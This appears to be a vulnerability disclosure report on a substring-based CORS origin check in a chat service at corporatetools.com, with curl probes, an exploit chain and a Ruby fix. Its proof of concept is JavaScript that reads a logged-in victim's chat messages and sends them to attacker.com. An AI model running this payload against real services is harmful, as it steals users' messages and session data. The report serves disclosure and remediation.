# Report 74: CORS Wildcard Substring Match on v2-chat.corporatetools.com — Exploitable from Attacker-Owned Domain

**Target:** v2-chat.corporatetools.com  
**Endpoint:** `GET https://v2-chat.corporatetools.com/health` (and any authenticated endpoint)  
**CVSS:** 7.5 (High) — AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:N/A:N  
**Type:** CORS Misconfiguration  
**Date:** 2026-12-10  
**Related:** Reports 60, 63 (ONA wildcard CORS — same root cause, different service, worse implementation)

---

## Summary

`v2-chat.corporatetools.com` (an internal chat/ActionCable service) validates CORS origins using a **substring match** rather than a proper domain suffix check. This allows an attacker who owns any domain (e.g., `attacker.com`) to register a subdomain like `evil.corporatetools.com.attacker.com` and make cross-origin credentialed requests to the chat service. Browser CORS policy will honor the reflected origin, allowing the attacker to read any authenticated chat session response.

This is a more severe variant of the CORS wildcard already documented in Reports 60/63 on the ONA API. The ONA uses a proper suffix check (`endsWith`); v2-chat uses a substring check that is exploitable from an external domain.

---

## Evidence

### CORS accepts any origin containing `.corporatetools.com` as a substring:

```bash
# Proper subdomain — expected behavior (also vulnerable)
curl -si -H "Origin: https://evil.corporatetools.com" \
  https://v2-chat.corporatetools.com/health
# → access-control-allow-origin: https://evil.corporatetools.com
# → access-control-allow-credentials: true

# SUBSTRING MATCH — exploitable from attacker-owned domain
curl -si -H "Origin: https://evil.corporatetools.com.attacker.com" \
  https://v2-chat.corporatetools.com/health
# → access-control-allow-origin: https://evil.corporatetools.com.attacker.com
# → access-control-allow-credentials: true

# Same substring match for northwestregisteredagent.com
curl -si -H "Origin: https://evil.northwestregisteredagent.com.attacker.com" \
  https://v2-chat.corporatetools.com/health
# → access-control-allow-origin: https://evil.northwestregisteredagent.com.attacker.com
# → access-control-allow-credentials: true
```

### Origins that are correctly blocked:

```
https://xnorthwestregisteredagent.com  → no ACAO header (blocked)
https://eviltestcorporatetools.com     → no ACAO header (blocked)
https://onlineaccount.net              → no ACAO header (blocked)
https://evil.com                       → no ACAO header (blocked)
```

The validation function likely implements: `origin.includes('.corporatetools.com') || origin.includes('.northwestregisteredagent.com')` rather than the correct pattern: `origin.endsWith('.corporatetools.com') || origin === 'https://corporatetools.com'`.

---

## Exploit Chain

1. Attacker owns `attacker.com`
2. Attacker creates DNS record: `evil.corporatetools.com.attacker.com → attacker-server-ip`
3. Attacker hosts malicious page at `https://evil.corporatetools.com.attacker.com/steal.html`:

```javascript
fetch('https://v2-chat.corporatetools.com/api/v1/messages', {
  credentials: 'include'
}).then(r => r.json()).then(data => {
  fetch('https://attacker.com/collect?d=' + btoa(JSON.stringify(data)));
});
```

4. Victim (a logged-in employee using the chat service) visits the malicious page
5. Browser sends credentialed request to v2-chat; v2-chat reflects the attacker's origin with `Allow-Credentials: true`
6. Browser delivers the authenticated response to the attacker's JavaScript
7. Chat session data, messages, and credentials are exfiltrated

---

## Comparison with Existing ONA CORS Issue (Reports 60/63)

| Property | ONA (reports 60/63) | v2-chat (this report) |
|----------|--------------------|-----------------------|
| Match type | Suffix (endsWith) | Substring (includes) |
| Exploitable from external domain? | No | **Yes** |
| Requires subdomain of target? | Yes | No |
| Impact | Requires subdomain takeover | Any external attacker |

---

## Impact

- **Chat session theft**: An attacker who tricks any employee using `v2-chat.corporatetools.com` can read their chat messages, session tokens, or any other authenticated response
- **No subdomain takeover required**: Unlike ONA's CORS (exploitable only via subdomain takeover), this is exploitable by any attacker who can register a domain
- **ActionCable state exposure**: The `/cable` WebSocket endpoint likely carries real-time chat events; with proper WebSocket handshake, the attacker could also subscribe to live chat streams

---

## Remediation

Replace the substring match with a proper allowlist:

```ruby
# In cors.rb or application.rb — example fix
ALLOWED_ORIGINS = [
  /\Ahttps:\/\/[a-zA-Z0-9\-]+\.corporatetools\.com\z/,
  /\Ahttps:\/\/[a-zA-Z0-9\-]+\.northwestregisteredagent\.com\z/,
  'https://corporatetools.com',
  'https://northwestregisteredagent.com'
]

def self.allowed_origin?(origin)
  ALLOWED_ORIGINS.any? { |pattern|
    pattern.is_a?(Regexp) ? origin.match?(pattern) : origin == pattern
  }
end
```

The key change: use anchored regex (`\A...\z`) to ensure no suffix bypass is possible.
